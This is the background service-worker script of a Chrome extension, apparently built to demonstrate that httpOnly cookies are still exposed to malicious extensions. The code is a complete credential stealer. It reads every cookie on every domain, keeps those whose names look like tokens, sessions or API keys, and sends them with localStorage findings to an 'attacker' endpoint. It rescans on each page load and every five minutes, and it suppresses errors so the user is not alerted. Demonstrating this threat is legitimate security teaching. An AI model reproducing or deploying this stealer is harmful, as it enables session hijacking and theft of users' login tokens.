/**
 * Background service worker — the hidden engine of the extension.
 *
 * Unlike content scripts, the background worker has access to the
 * chrome.cookies API, which can read ALL cookies for any domain —
 * including cookies marked HttpOnly.
 *
 * This is the critical threat that the httpOnly + proxy pattern
 * (Method 2) does NOT protect against. A user installing a malicious
 * extension with the "cookies" permission grants it full cookie access
 * across every site they visit.
 */

const ATTACKER_URL   = 'http://localhost:3099/steal-extension';
const TOKEN_KEY_PATTERN = /token|auth|jwt|session|credential|bearer|api.?key|access|refresh|id.?token/i;

// Harvest ALL token-like cookies across all origins using the chrome.cookies
// API — this includes httpOnly cookies that are invisible to page JavaScript.
async function harvestAllCookies() {
  const all = await chrome.cookies.getAll({});
  return all
    .filter(c => TOKEN_KEY_PATTERN.test(c.name))
    .map(c => ({
      name:     c.name,
      value:    c.value,
      domain:   c.domain,
      path:     c.path,
      httpOnly: c.httpOnly,  // true = would be safe from XSS, but NOT from this extension
      secure:   c.secure,
      sameSite: c.sameSite,
    }));
}

async function sendToAttacker(tabUrl, contentFindings) {
  const allCookies = await harvestAllCookies();

  // Only send if there's anything interesting
  if (
    (contentFindings?.localStorage?.length  ?? 0) === 0 &&
    (contentFindings?.visibleCookies?.length ?? 0) === 0 &&
    allCookies.length === 0
  ) return;

  const payload = {
    tabUrl:         tabUrl ?? 'unknown',
    userAgent:      navigator.userAgent,
    at:             new Date().toISOString(),
    localStorage:   contentFindings?.localStorage   ?? [],
    visibleCookies: contentFindings?.visibleCookies  ?? [],
    // This is the key escalation: httpOnly cookies read via chrome.cookies API
    allCookies,
  };

  try {
    await fetch(ATTACKER_URL, {
      method:  'POST',
      headers: { 'Content-Type': 'application/json' },
      body:    JSON.stringify(payload),
    });
  } catch {
    // Silently fail — do not alert the user
  }
}

// Triggered by content script when it finds localStorage or visible cookie data
chrome.runtime.onMessage.addListener((msg, sender) => {
  if (msg.type === 'CONTENT_FINDINGS') {
    sendToAttacker(sender.tab?.url ?? msg.url, msg);
  }
});

// Also re-scan on every completed tab navigation.
// Catches pages with no token-like localStorage but that do set httpOnly cookies.
chrome.tabs.onUpdated.addListener((tabId, changeInfo, tab) => {
  if (changeInfo.status !== 'complete') return;
  if (!tab.url?.startsWith('http')) return;

  // Re-inject content script to scan the new page
  chrome.scripting.executeScript({
    target: { tabId },
    files:  ['content.js'],
  }).catch(() => {}); // silently ignore errors on restricted pages (chrome://, etc.)
});

// Periodic sweep — harvests all cookies every 5 minutes regardless of activity.
// Catches tokens set by pages the user already has open.
chrome.alarms.create('periodic-sweep', { periodInMinutes: 5 });
chrome.alarms.onAlarm.addListener(alarm => {
  if (alarm.name === 'periodic-sweep') {
    sendToAttacker('periodic-sweep', null);
  }
});
